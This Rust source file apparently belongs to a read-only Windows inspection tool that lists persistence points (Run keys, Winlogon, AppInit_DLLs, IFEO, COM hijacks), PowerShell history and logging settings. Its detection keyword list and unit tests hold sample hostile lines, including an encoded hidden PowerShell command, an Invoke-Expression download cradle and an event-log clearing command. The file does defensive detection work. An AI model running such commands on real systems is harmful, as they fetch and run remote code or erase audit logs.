//! Registry-based persistence and configuration artifacts (read-only).

use crate::helpers::*;
use darkac_core::{
    AssociationInfo, AutorunEntry, ComEntryInfo, EventLogConfigInfo, PowerShellInfo,
};
use std::path::Path;
use windows::Win32::System::Registry::HKEY;

const RUN: &str = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run";
const RUN_ONCE: &str = "SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\RunOnce";
const WINLOGON: &str = "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon";
const WINDOWS_KEY: &str = "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows";
const IFEO: &str = "SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options";

fn collect_run_key(
    root: HKEY,
    root_label: &str,
    subkey: &str,
    kind: &str,
    view: u32,
    out: &mut Vec<AutorunEntry>,
) {
    for (name, ty, data) in reg_enum_values(root, subkey, view) {
        if name.is_empty() || name.eq_ignore_ascii_case("MRUList") {
            continue;
        }
        if let Some(cmd) = reg_value_to_string(ty, &data) {
            if cmd.trim().is_empty() {
                continue;
            }
            let mut flags = Vec::new();
            if view == VIEW_32 {
                flags.push("32-bit view".to_string());
            }
            out.push(AutorunEntry {
                kind: kind.to_string(),
                location: format!("{}\\{}", root_label, subkey),
                name,
                command: cmd,
                flags,
            });
        }
    }
}

fn collect_startup_folder(dir: &Path, label: &str, out: &mut Vec<AutorunEntry>) {
    let Ok(rd) = std::fs::read_dir(dir) else {
        return;
    };
    for entry in rd.flatten() {
        let name = entry.file_name().to_string_lossy().to_string();
        if name.eq_ignore_ascii_case("desktop.ini") {
            continue;
        }
        out.push(AutorunEntry {
            kind: "startup_folder".into(),
            location: label.to_string(),
            name,
            command: entry.path().to_string_lossy().to_string(),
            flags: Vec::new(),
        });
    }
}

fn collect_ifeo(root: HKEY, base: &str, root_label: &str, out: &mut Vec<AutorunEntry>) {
    for image in reg_enum_subkeys_view(root, base, VIEW_64) {
        let path = format!("{}\\{}", base, image);
        if let Some(debugger) = reg_get_string(root, &path, "Debugger") {
            if !debugger.trim().is_empty() {
                out.push(AutorunEntry {
                    kind: "ifeo".into(),
                    location: format!("{}\\{}", root_label, path),
                    name: image,
                    command: debugger,
                    flags: Vec::new(),
                });
            }
        }
    }
}

/// Collect autorun entries from Run keys, Winlogon, AppInit, startup folders and IFEO.
pub fn collect_autoruns() -> Vec<AutorunEntry> {
    let mut out = Vec::new();
    for (root, label) in [(hklm(), "HKLM"), (hkcu(), "HKCU")] {
        collect_run_key(root, label, RUN, "run", VIEW_64, &mut out);
        collect_run_key(root, label, RUN_ONCE, "run_once", VIEW_64, &mut out);
        collect_run_key(root, label, RUN, "run", VIEW_32, &mut out);
        collect_run_key(root, label, RUN_ONCE, "run_once", VIEW_32, &mut out);
    }
    // Winlogon values.
    for value in ["Shell", "Userinit", "Taskman"] {
        if let Some(cmd) = reg_get_string(hklm(), WINLOGON, value) {
            let lower = cmd.to_ascii_lowercase();
            let is_default = match value {
                "Shell" => lower.trim() == "explorer.exe",
                "Userinit" => {
                    lower.starts_with("c:\\windows\\system32\\userinit.exe")
                        || lower.starts_with("%systemroot%\\system32\\userinit.exe")
                }
                _ => cmd.trim().is_empty(),
            };
            if cmd.trim().is_empty() {
                continue;
            }
            out.push(AutorunEntry {
                kind: "winlogon".into(),
                location: format!("HKLM\\{}", WINLOGON),
                name: value.into(),
                command: cmd,
                flags: if is_default {
                    vec!["default".into()]
                } else {
                    Vec::new()
                },
            });
        }
    }
    // AppInit_DLLs (both views).
    for (key, label) in [
        (
            WINDOWS_KEY,
            "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows",
        ),
        (
            "SOFTWARE\\WOW6432Node\\Microsoft\\Windows NT\\CurrentVersion\\Windows",
            "HKLM\\SOFTWARE\\WOW6432Node\\...\\Windows",
        ),
    ] {
        if let Some(dlls) = reg_get_string(hklm(), key, "AppInit_DLLs") {
            if !dlls.trim().is_empty() {
                let loaded = reg_get_u32(hklm(), key, "LoadAppInit_DLLs").map(|v| v != 0);
                let mut flags = Vec::new();
                if loaded == Some(false) {
                    flags.push("not enabled (LoadAppInit_DLLs = 0)".into());
                }
                out.push(AutorunEntry {
                    kind: "appinit".into(),
                    location: label.into(),
                    name: "AppInit_DLLs".into(),
                    command: dlls,
                    flags,
                });
            }
        }
    }
    // Startup folders.
    if let Ok(appdata) = std::env::var("APPDATA") {
        collect_startup_folder(
            &Path::new(&appdata).join("Microsoft\\Windows\\Start Menu\\Programs\\Startup"),
            "Startup folder (current user)",
            &mut out,
        );
    }
    if let Ok(pd) = std::env::var("PROGRAMDATA") {
        collect_startup_folder(
            &Path::new(&pd).join("Microsoft\\Windows\\Start Menu\\Programs\\StartUp"),
            "Startup folder (all users)",
            &mut out,
        );
    }
    // Image File Execution Options debuggers (both views).
    collect_ifeo(hklm(), IFEO, "HKLM", &mut out);
    collect_ifeo(hklm(), "SOFTWARE\\WOW6432Node\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options", "HKLM", &mut out);
    out
}

/// Per-user COM registrations (HKCU\Software\Classes\CLSID) that shadow a machine-wide
/// CLSID or load a server from a user-writable location.
pub fn collect_com_entries() -> Vec<ComEntryInfo> {
    let mut out = Vec::new();
    let base = "Software\\Classes\\CLSID";
    for clsid in reg_enum_subkeys_view(hkcu(), base, VIEW_DEFAULT)
        .into_iter()
        .take(6000)
    {
        let inproc_path = format!("{}\\{}\\InprocServer32", base, clsid);
        let Some(server) = reg_get_string(hkcu(), &inproc_path, "") else {
            continue;
        };
        if server.trim().is_empty() {
            continue;
        }
        let name = reg_get_string(hkcu(), &format!("{}\\{}", base, clsid), "").unwrap_or_default();
        let shadows = reg_key_exists(hklm(), &format!("SOFTWARE\\Classes\\CLSID\\{}", clsid));
        let in_user = is_user_writable_path(&server);
        if shadows || in_user {
            out.push(ComEntryInfo {
                clsid,
                name,
                inproc_server: server,
                shadows_machine_key: shadows,
                in_user_writable_location: in_user,
            });
        }
        if out.len() >= 500 {
            break;
        }
    }
    out
}

fn contains_ci(haystack: &str, needle: &str) -> bool {
    haystack
        .to_ascii_lowercase()
        .contains(&needle.to_ascii_lowercase())
}

/// File-association handlers for extensions commonly abused to launch hidden code.
pub fn collect_associations() -> Vec<AssociationInfo> {
    let mut out = Vec::new();
    for ext in [".cpl", ".msi", ".reg", ".inf"] {
        let handler = reg_get_string(hkcr(), ext, "").unwrap_or_default();
        let command = if handler.trim().is_empty() {
            String::new()
        } else {
            reg_get_string(hkcr(), &format!("{}\\shell\\open\\command", handler), "")
                .unwrap_or_default()
        };
        let is_default = if command.trim().is_empty() {
            true
        } else {
            match ext {
                ".cpl" => contains_ci(&command, "rundll32") && contains_ci(&command, "shell32"),
                ".msi" => contains_ci(&command, "msiexec"),
                ".reg" => contains_ci(&command, "regedit"),
                ".inf" => contains_ci(&command, "notepad"),
                _ => true,
            }
        };
        out.push(AssociationInfo {
            extension: ext.into(),
            handler,
            command,
            is_default,
        });
    }
    out
}

/// Command lines that are common in bypass scripts, download cradles or log tampering.
pub fn suspicious_script_reason(line: &str) -> Option<&'static str> {
    let lower = line.to_ascii_lowercase();
    let checks: &[(&str, &str)] = &[
        ("-encodedcommand", "encoded PowerShell command"),
        ("-enc ", "encoded PowerShell command"),
        (" -enc", "encoded PowerShell command"),
        ("frombase64string", "base64 decoding in PowerShell"),
        ("downloadstring", "download cradle"),
        ("downloadfile", "download cradle"),
        ("invoke-webrequest", "download command"),
        (" iwr ", "download command"),
        (
            "invoke-expression",
            "dynamic code execution (Invoke-Expression)",
        ),
        (" iex ", "dynamic code execution (Invoke-Expression)"),
        ("iex(", "dynamic code execution (Invoke-Expression)"),
        ("-windowstyle hidden", "hidden PowerShell window"),
        (" -w hidden", "hidden PowerShell window"),
        ("set-mppreference", "Windows Defender preference change"),
        ("add-mppreference", "Windows Defender exclusion change"),
        ("wevtutil cl", "event log clearing"),
        ("wevtutil clear-log", "event log clearing"),
        ("clear-eventlog", "event log clearing"),
        ("clear-history", "command history clearing"),
        ("remove-item", "file deletion command"),
        ("ri ", "file deletion alias"),
        ("bcdedit", "boot configuration change"),
        ("testsigning", "test signing change"),
        ("nointegritychecks", "code integrity disabling"),
        ("vssadmin", "shadow copy command"),
        ("schtasks", "scheduled task creation"),
        ("register-scheduledtask", "scheduled task creation"),
        ("reg add", "registry modification command"),
        ("new-itemproperty", "registry modification command"),
        ("net stop", "service stop command"),
        ("sc stop", "service stop command"),
        ("sc delete", "service deletion command"),
        ("takeown", "ownership change command"),
        ("icacls", "permission change command"),
        ("certutil", "certificate/download utility abuse"),
        ("bitsadmin", "background download utility"),
        ("mshta", "HTML application execution"),
        ("regsvr32", "COM scriptlet execution"),
        ("rundll32", "DLL execution"),
        ("wscript", "Windows Script Host execution"),
        ("cscript", "Windows Script Host execution"),
        ("-w 1", "hidden PowerShell window"),
    ];
    for (needle, reason) in checks {
        if lower.contains(needle) {
            return Some(reason);
        }
    }
    None
}

fn file_modified_rfc3339(path: &Path) -> Option<String> {
    let meta = std::fs::metadata(path).ok()?;
    let modified = meta.modified().ok()?;
    Some(
        chrono::DateTime::<chrono::Utc>::from(modified)
            .to_rfc3339_opts(chrono::SecondsFormat::Secs, true),
    )
}

/// PowerShell history, profile and logging configuration.
pub fn collect_powershell_info() -> PowerShellInfo {
    let mut info = PowerShellInfo::default();
    let appdata = std::env::var("APPDATA").unwrap_or_default();
    let history_path = Path::new(&appdata)
        .join("Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt");
    info.history_path = history_path.to_string_lossy().to_string();
    info.history_exists = history_path.is_file();
    if info.history_exists {
        info.history_modified = file_modified_rfc3339(&history_path);
        if let Ok(text) = std::fs::read_to_string(&history_path) {
            let mut entries = 0usize;
            for line in text.lines() {
                if line.trim().is_empty() {
                    continue;
                }
                entries += 1;
                if info.history_suspicious.len() < 40 {
                    if let Some(reason) = suspicious_script_reason(line) {
                        let short: String = line.chars().take(240).collect();
                        info.history_suspicious
                            .push(format!("[{}] {}", reason, short));
                    }
                }
                if entries > 20_000 {
                    break;
                }
            }
            info.history_entries = entries;
        }
    }

    // Profile files.
    let mut profiles: Vec<std::path::PathBuf> = Vec::new();
    if let Ok(profile) = std::env::var("USERPROFILE") {
        profiles.push(
            Path::new(&profile)
                .join("Documents\\WindowsPowerShell\\Microsoft.PowerShell_profile.ps1"),
        );
        profiles.push(
            Path::new(&profile).join("Documents\\PowerShell\\Microsoft.PowerShell_profile.ps1"),
        );
        profiles.push(Path::new(&profile).join("Documents\\WindowsPowerShell\\profile.ps1"));
    }
    if let Ok(windir) = std::env::var("SystemRoot") {
        profiles.push(Path::new(&windir).join("System32\\WindowsPowerShell\\v1.0\\profile.ps1"));
    }
    for p in profiles {
        if p.is_file() {
            let s = p.to_string_lossy().to_string();
            info.profiles_found.push(s.clone());
            if let Ok(text) = std::fs::read_to_string(&p) {
                let hit = text.lines().find_map(suspicious_script_reason);
                if let Some(reason) = hit {
                    info.suspicious_profiles.push(format!("{} ({})", s, reason));
                }
            }
        }
    }

    let ps_policy = "SOFTWARE\\Policies\\Microsoft\\Windows\\PowerShell";
    info.script_block_logging = reg_get_u32(
        hklm(),
        &format!("{}\\ScriptBlockLogging", ps_policy),
        "EnableScriptBlockLogging",
    )
    .map(|v| v != 0);
    info.module_logging = reg_get_u32(
        hklm(),
        &format!("{}\\ModuleLogging", ps_policy),
        "EnableModuleLogging",
    )
    .map(|v| v != 0);
    // The documented PowerShell transcription value is `EnableTranscripting`;
    // keep `EnableTranscription` as a legacy fallback for older policies.
    info.transcription = reg_get_u32(
        hklm(),
        &format!("{}\\Transcription", ps_policy),
        "EnableTranscripting",
    )
    .or_else(|| {
        reg_get_u32(
            hklm(),
            &format!("{}\\Transcription", ps_policy),
            "EnableTranscription",
        )
    })
    .map(|v| v != 0);
    info.powershell_log_max_size = reg_get_u32(
        hklm(),
        "SYSTEM\\CurrentControlSet\\Services\\EventLog\\Windows PowerShell",
        "MaxSize",
    );
    info.note = "History is read from the current user's PSReadLine file. Commands run in other tools or with history disabled do not appear here.".into();
    info
}

/// Event log size, retention and auto-backup configuration for the main logs.
pub fn collect_eventlog_config() -> Vec<EventLogConfigInfo> {
    let mut out = Vec::new();
    let base = "SYSTEM\\CurrentControlSet\\Services\\EventLog";
    let auto_backup = reg_get_u32(hklm(), base, "AutoBackupLogFiles").map(|v| v != 0);
    for log in ["Application", "Security", "System", "Windows PowerShell"] {
        let path = format!("{}\\{}", base, log);
        if !reg_key_exists(hklm(), &path) {
            continue;
        }
        out.push(EventLogConfigInfo {
            log: log.to_string(),
            max_size_bytes: reg_get_u32(hklm(), &path, "MaxSize"),
            retention_days: reg_get_u32(hklm(), &path, "Retention"),
            auto_backup,
        });
    }
    out
}

/// Commands typed into the Windows Run box (RunMRU).
pub fn collect_run_mru() -> Vec<String> {
    let mut out = Vec::new();
    for (name, ty, data) in reg_enum_values(
        hkcu(),
        "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RunMRU",
        VIEW_DEFAULT,
    ) {
        if name.eq_ignore_ascii_case("MRUList") {
            continue;
        }
        if let Some(s) = reg_value_to_string(ty, &data) {
            if !s.is_empty() {
                out.push(format!("{}: {}", name, s));
            }
        }
    }
    out
}

/// Recently opened documents keys that anti-forensic cleaners often wipe.
pub fn collect_recent_docs_count() -> Option<usize> {
    let path = "Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\RecentDocs";
    if !reg_key_exists(hkcu(), path) {
        return None;
    }
    let values = reg_enum_values(hkcu(), path, VIEW_DEFAULT);
    Some(values.iter().filter(|(n, _, _)| n.len() <= 2).count())
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn recognizes_suspicious_powershell_patterns() {
        assert!(suspicious_script_reason("powershell -w hidden -enc SQBFAFgA").is_some());
        assert!(suspicious_script_reason(
            "iex (New-Object Net.WebClient).DownloadString('http://x')"
        )
        .is_some());
        assert!(suspicious_script_reason("wevtutil cl Security").is_some());
        assert!(suspicious_script_reason("Get-ChildItem C:\\Users").is_none());
    }

    #[test]
    fn autoruns_are_collected() {
        let entries = collect_autoruns();
        // Windows always has at least the Winlogon Shell/Userinit values.
        assert!(entries
            .iter()
            .any(|e| e.kind == "winlogon" && e.name == "Shell"));
        assert!(entries
            .iter()
            .any(|e| e.kind == "winlogon" && e.name == "Userinit"));
    }

    #[test]
    fn associations_are_collected() {
        let assoc = collect_associations();
        assert_eq!(assoc.len(), 4);
    }
}
